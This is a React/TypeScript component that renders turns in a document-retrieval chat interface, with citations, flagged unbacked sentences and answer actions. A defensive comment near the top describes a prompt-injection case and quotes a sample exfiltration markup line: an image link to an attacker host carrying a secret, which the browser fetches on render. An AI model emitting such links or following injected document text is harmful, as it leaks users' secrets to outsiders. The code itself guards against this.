import { memo, useMemo, useRef, useState } from 'react';
import type { Components } from 'react-markdown';
import type {
  LlmProvider,
  CitationResponse,
  DocumentTask,
  PassageNarrowing,
} from '../api/types';
import type { SourceChange } from '../utils/citationFreshness';
import { formatTurnTime } from '../utils/exportChat';
import { UNBACKED_HREF, citationNumberFromHref, linkCitations, markUnbacked } from '../utils/citations';
import { useMarkdownRenderer } from './markdownLoader';
import ExternalLink from './chat/ExternalLink';
import { MARKDOWN_COMPONENTS } from './chat/markdownComponents';
import StreamingSkeleton from './StreamingSkeleton';
import AnswerFlags from './chat/AnswerFlags';
import WhyThisAnswer from './chat/WhyThisAnswer';
import AnswerVersions from './chat/AnswerVersions';
import AnswerActions from './chat/AnswerActions';
import type { ReformatStyle } from './chat/ReformatMenu';
import AnswerSources from './chat/AnswerSources';
import AddAnswerForm from './AddAnswerForm';
import QuestionTurn from './chat/QuestionTurn';
import InlineCitation from './chat/InlineCitation';
import { groundingNotes } from './chat/groundingNotes';
import type { ChatTurn, FeedbackPayload } from './chat/types';
import { type AskAgain, askAgain } from './chat/askAgain';
import { quotesOf } from './chat/quotes';
import { STREAMING_STAGE_LABELS } from '../utils/stages';
import './ChatMessage.css';
import { formatCost } from '../utils/cost';

// Answers quote retrieved documents, and a poisoned document can steer the model into
// writing `![](https://attacker/?q=<secret>)` — which the browser would fetch the moment
// it rendered, no click needed. Show the alt text instead of loading anything.
//
// Headings move down to h3-h6: an answer's "# Summary" sat as a second <h1> under the
// conversation title's, and screen-reader heading navigation treated each answer's
// headings as top-level sections of the page.
// Error turns created before this page load are history, not news: announcing each one
// as an alert on every conversation switch or reload read out stale failures.
const SESSION_STARTED_AT = Date.now();
// Error turns already announced this session: the thread remounts per conversation, and
// switching back re-announced every error in it.
const announcedErrors = new Set<string>();

/** Whether an error turn mounting now should be announced (once, and only if new). */
function announceOnce(turn: ChatTurn): boolean {
  if (turn.role !== 'error' || turn.timestamp < SESSION_STARTED_AT) return false;
  if (announcedErrors.has(turn.id)) return false;
  announcedErrors.add(turn.id);
  return true;
}

export interface ChatMessageProps {
  turn: ChatTurn;
  engineerMode: boolean;
  /** Asked or answered while this conversation is open: it animates in (a conversation
   *  opened from the list shows at once, not every turn fading in together). */
  entering?: boolean;
  // Set only on the single turn actively streaming; undefined means "not this one".
  streamStage?: string;
  // The streaming turn's question was asked at this time (epoch ms): the wait shown.
  streamStartedAt?: number;
  // How long the local model should take to read the prompt, from the server.
  streamEtaMs?: number | null;
  /** Another tab is writing this answer (the last one): its stored copy says "stopped". */
  answeringElsewhere?: boolean;
  currentModelLabel?: string;
  // `task`: the whole-document task the question was (a summary), repeated as one.
  onRetry?: AskAgain;
  // Regenerate skips the server's answer cache; onRetry is used when this is absent.
  onRegenerate?: AskAgain;
  // Edit a user turn and ask again (a fork — the original conversation is kept).
  onEditQuestion?: (turnId: string, question: string) => void;
  // The question a "Regenerate" click on this (assistant) turn should re-ask —
  // undefined on any turn that isn't a regenerate-able assistant answer. Computed by
  // ChatThread from array position; see precedingUserTurns there.
  regenerateQuestion?: string;
  // The task of that question, when it was a summary or comparison.
  regenerateTask?: DocumentTask;
  regenerateNarrowing?: PassageNarrowing;
  // Off (undefined/false) unless the server has AppSettings.feedback_enabled set —
  // sourced from PublicConfigResponse.feedback_enabled via App.tsx.
  feedbackEnabled?: boolean;
  // Presentational: ChatMessage reports what happened (rating + everything needed to
  // build the request) and leaves the actual POST /feedback call to the caller — see
  // FeedbackPayload above.
  onFeedback?: (payload: FeedbackPayload) => void;
  /** `highlights`: the cited passages to mark in the document (CitationResponse.spans). */
  onOpenSource?: (
    filename: string,
    chunkId: string,
    highlights?: string[],
    workspace?: string | null,
  ) => void;
  onCitationHover?: (citation: CitationResponse) => void;
  onCitationLeave?: () => void;
  // A question is in flight: Regenerate and Retry would be silently ignored by useChat.
  busy?: boolean;
  // Ask one of the turn's suggested follow-ups; set only on the latest answer.
  onAskFollowup?: (question: string) => void;
  // The last turn is this question with no answer after it (stopped before the first
  // frame, or a reload during retrieval): offer to ask it again.
  unanswered?: boolean;
  // An answer whose best passage scored under this reads as weakly supported (the
  // server's RERANK_MIN_SCORE plus a margin); undefined: no badge.
  weakSupportBelow?: number;
  // A "not found" answer's next steps: ask the question again over every document
  // (offered when it was asked within some), or look at the closest passages.
  onAskEverywhere?: (question: string) => void;
  onSearchPassages?: (question: string) => void;
  /** Write the answer the documents lack (full key): the new document's name. */
  onAddAnswer?: (question: string, answer: string) => Promise<string>;
  /** Says something on the thread's one status line (a message carries no live region). */
  onAnnounce?: (message: string) => void;
  /** Save or unsave this answer. */
  onToggleSaved?: (turnId: string, saved: boolean) => void;
  /** Whether a cited document was deleted or uploaded again after this answer. */
  sourceChangeOf?: (filename: string, answeredAtMs: number) => SourceChange | null;
  /** What ``sourceChangeOf`` says of each of this turn's sources, as a key: the thread
   *  passes a stable ``sourceChangeOf``, so this is what re-renders a turn whose cited
   *  document was deleted or uploaded again (and only that turn). */
  sourceChanges?: string;
  /** Copy a link back to this answer (it opens in this browser). */
  onCopyLink?: (turnId: string) => void;
  /** Share this answer by link (SHARES_ENABLED): a frozen copy others can open. */
  onShareLink?: (turnId: string) => void;
  /** Take the question to the scheduled questions' form (SCHEDULED_QUESTIONS_ENABLED). */
  onSchedule?: (question: string) => void;
  /** Ask a next question within this answer's cited passages (they go to the basket). */
  onAskWithin?: (sources: CitationResponse[]) => void;
  /** Ask this answer's question again in another shape or language (Reformat). */
  onReformat?: (
    question: string,
    narrowing: PassageNarrowing | undefined,
    style: ReformatStyle,
    replaces: string,
  ) => void;
  /** Other models an answer can be asked again of (Reformat → "Ask …"). */
  otherProviders?: Array<{ id: LlmProvider; label: string }>;
  /** Ask for the rest of an answer cut off at the token limit (its trace's prompt). */
  onContinue?: (
    question: string,
    narrowing: PassageNarrowing | undefined,
    traceId: string,
    replaces: string,
  ) => void;
  /** This turn's position among the conversation's answers (1-based), for its label. */
  answerNumber?: number;
  /** Make one of this answer's earlier versions the answer again. */
  onUseVersion?: (turnId: string, index: number) => void;
}

export type { AskAgain } from './chat/askAgain';
export type { AnswerStyle, AnswerVersion, ChatTurn, FeedbackPayload } from './chat/types';

function formatDuration(totalMs: number): string {
  return `${(totalMs / 1000).toFixed(2)}s`;
}



function ChatMessage({
  turn,
  engineerMode,
  entering = false,
  streamStage,
  currentModelLabel,
  onRetry,
  onRegenerate,
  onEditQuestion,
  regenerateQuestion,
  regenerateTask,
  regenerateNarrowing,
  feedbackEnabled,
  onFeedback,
  onOpenSource,
  onCitationHover,
  onCitationLeave,
  busy = false,
  onAskFollowup,
  unanswered = false,
  weakSupportBelow,
  streamStartedAt,
  streamEtaMs,
  answeringElsewhere = false,
  onAskEverywhere,
  onSearchPassages,
  onAddAnswer,
  onAnnounce,
  onToggleSaved,
  sourceChangeOf,
  answerNumber,
  onCopyLink,
  onShareLink,
  onSchedule,
  onAskWithin,
  onReformat,
  onContinue,
  otherProviders,
  onUseVersion,
}: ChatMessageProps) {
  const markNotRelevant = (source: CitationResponse) => {
    if (!regenerateQuestion || !onFeedback) return;
    onFeedback({
      turnId: turn.id,
      rating: 'down',
      question: regenerateQuestion,
      answerExcerpt: turn.content,
      citedFilenames: [source.filename],
      traceId: turn.traceId,
      kind: regenerateTask ? 'summary' : turn.followUp ? 'follow_up' : 'question',
      citationSourceNumber: source.source_number,
    });
  };

  const [addingAnswer, setAddingAnswer] = useState(false);
  const addAnswerRef = useRef<HTMLButtonElement | null>(null);
  const [alerting] = useState(() => announceOnce(turn));
  const selfCheckRef = useRef<HTMLDetailsElement | null>(null);
  const showFlagged = (text: string) => {
    const details = selfCheckRef.current;
    if (!details) return;
    details.open = true;
    const words = text.trim();
    const items = [...details.querySelectorAll<HTMLLIElement>('li[data-flagged]')];
    const item = items.find((li) => words && (li.textContent ?? '').includes(words)) ?? items[0];
    item?.scrollIntoView?.({ block: 'nearest' });
    item?.focus();
  };
  const showSkeleton = streamStage !== undefined && turn.content === '';
  const Markdown = useMarkdownRenderer();
  // [n] markers become buttons that open (and on hover preview) the source they cite.
  const markdownComponents = useMemo<Components>(() => {
    const byNumber = new Map(turn.sources.map((source) => [source.source_number, source]));
    return {
      ...MARKDOWN_COMPONENTS,
      a: ({ href, children }) => {
        if (href === UNBACKED_HREF) {
          return (
            <mark className="chat-message__unbacked" title="No passage it cites backs this" data-testid="answer-unbacked">
              {/* Clicked: the self-check's own line for it, opened and in view. */}
              <button
                type="button"
                className="chat-message__unbacked-link"
                onClick={(event) => showFlagged(event.currentTarget.textContent ?? '')}
              >
                {children}
              </button>
              {/* The highlight and its title reach neither a screen reader nor a touch. */}
              <span className="visually-hidden"> (not backed by its cited passages)</span>
            </mark>
          );
        }
        const number = citationNumberFromHref(href);
        if (number === null) return <ExternalLink href={href}>{children}</ExternalLink>;
        const source = byNumber.get(number);
        if (!source) return <>[{number}]</>;
        return (
          <InlineCitation
            number={number}
            source={source}
            onOpen={() => onOpenSource?.(source.filename, source.chunk_id, quotesOf(source), source.workspace)}
            onHoverStart={() => onCitationHover?.(source)}
            onHoverEnd={onCitationLeave}
          />
        );
      },
    };
  }, [turn.sources, onOpenSource, onCitationHover, onCitationLeave]);
  const linkedContent = useMemo(() => {
    const highest = turn.sources.reduce((max, source) => Math.max(max, source.source_number), 0);
    // The self-check's flagged sentences marked where they stand (and listed below).
    // Not while it is being continued: the list the marks lead to isn't shown then.
    const flagged =
      streamStage === undefined ? (turn.flaggedSentences ?? []).map((item) => item.sentence) : [];
    return linkCitations(flagged.length ? markUnbacked(turn.content, flagged) : turn.content, highest);
  }, [turn.content, turn.sources, turn.flaggedSentences, streamStage]);
  const timings = turn.timings;
  const showMeta = engineerMode && turn.role === 'assistant' && !showSkeleton && timings !== null;

  return (
    <div
      className={`chat-message${entering ? ' chat-message--new' : ''}${
        streamStage !== undefined && !showSkeleton ? ' chat-message--streaming' : ''
      }`}
      data-testid="chat-message"
      data-role={turn.role}
      data-turn-id={turn.id}
      // Jump points for screen readers (and j/k): each question and answer is one.
      role="article"
      tabIndex={-1}
      aria-label={
        turn.role === 'user'
          ? 'Question'
          : turn.role === 'assistant'
            ? `Answer${answerNumber ? ` ${answerNumber}` : ''}${turn.saved ? ', saved' : ''}`
            : 'Error'
      }
    >
      {turn.role === 'user' && (
        <QuestionTurn turn={turn} busy={busy} unanswered={unanswered} onRetry={onRetry} onEditQuestion={onEditQuestion} />
      )}

      {turn.role === 'assistant' && (
        <div className="chat-message__row">
          <span className="chat-message__gutter chat-message__gutter--answer" aria-hidden="true">
            A
          </span>
          <div className="chat-message__answer" dir="auto">
            {showSkeleton ? (
              <StreamingSkeleton stage={streamStage} startedAt={streamStartedAt} etaMs={streamEtaMs} />
            ) : (
              <div className="chat-message__markdown">
                {Markdown ? (
                  <Markdown
                    text={linkedContent}
                    components={markdownComponents}
                    streaming={streamStage !== undefined}
                  />
                ) : (
                  // The raw answer, not linkedContent: its citation links would show as
                  // "[1](#docrag-cite-1)" until the renderer arrives.
                  <p className="chat-message__plain">{turn.content}</p>
                )}
              </div>
            )}
            {/* A stage after the text has started (checking citations): a whole extra
                generation on a local model, with the answer otherwise sitting still. */}
            {streamStage !== undefined && !showSkeleton && !STREAMING_STAGE_LABELS.has(streamStage) && (
              <div className="chat-message__stage" data-testid="chat-message-stage">
                <span className="chat-message__stage-spinner" aria-hidden="true" />
                {streamStage}
              </div>
            )}
            <div className="chat-message__meta-row">
              <AnswerFlags
                turn={turn}
                weakSupportBelow={weakSupportBelow}
                answeringElsewhere={answeringElsewhere}
              />
              <time
                className="chat-message__timestamp mono"
                dateTime={new Date(turn.timestamp).toISOString()}
              >
                {formatTurnTime(turn.timestamp)}
              </time>
              <AnswerActions
                turn={turn}
                streamStage={streamStage}
                busy={busy}
                onAnnounce={onAnnounce}
                onCopyLink={onCopyLink}
                onShareLink={onShareLink}
                onSchedule={onSchedule}
                onAskWithin={onAskWithin}
                onToggleSaved={onToggleSaved}
                regenerateQuestion={regenerateQuestion}
                regenerateTask={regenerateTask}
                regenerateNarrowing={regenerateNarrowing}
                onRetry={onRetry}
                onRegenerate={onRegenerate}
                onContinue={onContinue}
                onReformat={onReformat}
                otherProviders={otherProviders}
                feedbackEnabled={feedbackEnabled}
                onFeedback={onFeedback}
              />
            </div>
            {!streamStage && turn.searchedAs && (
              <p className="chat-message__searched-as mono" data-testid="chat-message-searched-as">
                Searched as: <span dir="auto">{turn.searchedAs}</span>
              </p>
            )}
            {!streamStage && turn.flaggedSentences && turn.flaggedSentences.length > 0 && (
              <details className="chat-message__notes" data-testid="answer-self-check" ref={selfCheckRef}>
                <summary>
                  {turn.flaggedSentences.length === 1
                    ? 'One sentence isn’t backed by the passages it cites'
                    : `${turn.flaggedSentences.length} sentences aren’t backed by the passages they cite`}
                </summary>
                <ul>
                  {turn.flaggedSentences.map((flagged, index) => (
                    <li key={index} dir="auto" data-flagged={index} tabIndex={-1}>
                      “{flagged.sentence}”
                      {flagged.status === 'numbers_differ'
                        ? ` — the passages don’t state ${flagged.missingNumbers?.join(', ') || 'its numbers'}`
                        : ' — no passage says this'}
                    </li>
                  ))}
                </ul>
              </details>
            )}
            {!streamStage && turn.registerNote && (
              <p className="chat-message__register" dir="auto" data-testid="chat-message-register">
                {turn.registerNote}
              </p>
            )}
            {!streamStage && groundingNotes(turn).length > 0 && (
              <div className="chat-message__notes" data-testid="chat-message-notes">
                <p>{groundingNotes(turn).join(' ')}</p>
                {turn.notFound && regenerateQuestion && !regenerateTask && (
                  <div className="chat-message__note-actions">
                    {turn.scoped && onAskEverywhere && (
                      <button
                        type="button"
                        className="chat-message__action"
                        aria-disabled={busy || undefined}
                        onClick={() => !busy && onAskEverywhere(regenerateQuestion)}
                        data-testid="chat-message-ask-everywhere"
                      >
                        Ask across all documents
                      </button>
                    )}
                    {onSearchPassages && (
                      <button
                        type="button"
                        className="chat-message__action"
                        onClick={() => onSearchPassages(regenerateQuestion)}
                        data-testid="chat-message-search-passages"
                      >
                        Search the passages
                      </button>
                    )}
                    {onAddAnswer && (
                      <button
                        type="button"
                        className="chat-message__action"
                        ref={addAnswerRef}
                        onClick={() => setAddingAnswer((open) => !open)}
                        aria-expanded={addingAnswer}
                        data-testid="chat-message-add-answer"
                      >
                        Add the answer
                      </button>
                    )}
                  </div>
                )}
                {addingAnswer && onAddAnswer && regenerateQuestion && (
                  <AddAnswerForm
                    // A follow-up means nothing on its own: as it was searched for.
                    question={turn.searchedAs ?? regenerateQuestion}
                    onAdd={onAddAnswer}
                    // Over every document: the new one is in no scope chosen before.
                    onAskAgain={onAskEverywhere && (() => onAskEverywhere(regenerateQuestion))}
                    busy={busy}
                    onClose={() => {
                      setAddingAnswer(false);
                      addAnswerRef.current?.focus();
                    }}
                  />
                )}
              </div>
            )}
            {turn.versions && turn.versions.length > 0 && !streamStage && (
              <AnswerVersions
                versions={turn.versions}
                current={turn.content}
                onUse={onUseVersion && !busy ? (index) => onUseVersion(turn.id, index) : undefined}
                components={MARKDOWN_COMPONENTS}
                onOpenSource={
                  onOpenSource
                    ? (filename, chunkId, workspace) => onOpenSource(filename, chunkId, undefined, workspace)
                    : undefined
                }
              />
            )}
            <AnswerSources
              turn={turn}
              busy={busy}
              onOpenSource={onOpenSource}
              onCitationHover={onCitationHover}
              onCitationLeave={onCitationLeave}
              sourceChangeOf={sourceChangeOf}
              onNotRelevant={
                feedbackEnabled && onFeedback && regenerateQuestion && !streamStage
                  ? markNotRelevant
                  : undefined
              }
              onAskWithout={
                regenerateQuestion && onRetry && !regenerateTask && !streamStage && !turn.incomplete
                  ? (source) =>
                      askAgain(onRegenerate ?? onRetry, regenerateQuestion, undefined, {
                        ...regenerateNarrowing,
                        exclude_chunk_ids: [
                          ...(regenerateNarrowing?.exclude_chunk_ids ?? []),
                          source.chunk_id,
                        ].slice(-100),
                      })
                  : undefined
              }
            />
            {turn.followups && onAskFollowup && !streamStage && (
              <div className="chat-message__followups" role="group" aria-label="Suggested follow-up questions">
                {turn.followups.map((question) => (
                  <button
                    key={question}
                    type="button"
                    className="chat-message__followup"
                    aria-disabled={busy || undefined}
                    onClick={() => !busy && onAskFollowup(question)}
                    data-testid="chat-message-followup"
                  >
                    {question}
                  </button>
                ))}
              </div>
            )}
            {!engineerMode && !showSkeleton && streamStage === undefined && turn.content && !turn.incomplete && (
              <WhyThisAnswer
                turn={turn}
                weakSupportBelow={weakSupportBelow}
                summary={regenerateTask !== undefined}
                picked={Boolean(regenerateNarrowing?.chunk_ids?.length)}
              />
            )}
            {showMeta && timings && (
              <div className="chat-message__engineer-meta mono">
                <span>{formatDuration(timings.total_ms)}</span>
                {(turn.model ?? currentModelLabel) && <span>{turn.model ?? currentModelLabel}</span>}
                {turn.usage && (
                  <span data-testid="chat-message-usage">
                    {turn.usage.prompt + turn.usage.completion} tokens
                    {turn.usage.costUsd !== undefined ? ` · ${formatCost(turn.usage.costUsd)}` : ''}
                  </span>
                )}
              </div>
            )}
          </div>
        </div>
      )}

      {turn.role === 'error' && (
        <div className="chat-message__row">
          <span className="chat-message__gutter chat-message__gutter--error" aria-hidden="true">
            !
          </span>
          <div
            className="chat-message__error"
            role={alerting ? 'alert' : undefined}
          >
            {turn.content}
            {turn.question && onRetry && (
              <button
                type="button"
                className="chat-message__retry"
                aria-disabled={busy || undefined}
                onClick={() => !busy && askAgain(onRetry, turn.question!, turn.task, turn.narrowing)}
                data-testid="chat-message-retry"
              >
                Retry
              </button>
            )}
          </div>
        </div>
      )}
    </div>
  );
}

// Default shallow-compare memo is sufficient: `turn` keeps referential identity for
// every turn except the one an update actually targets (see useChat's
// updateAssistantTurn), and the callback props are stabilized at their App.tsx source
// (askQuestion, onOpenSource, onCitationLeave) or are native useState setters
// (onCitationHover). Without this, every prior answer's ReactMarkdown re-parses on
// every SSE delta of the currently streaming turn — cost scales with conversation
// length instead of staying O(1).
export default memo(ChatMessage);
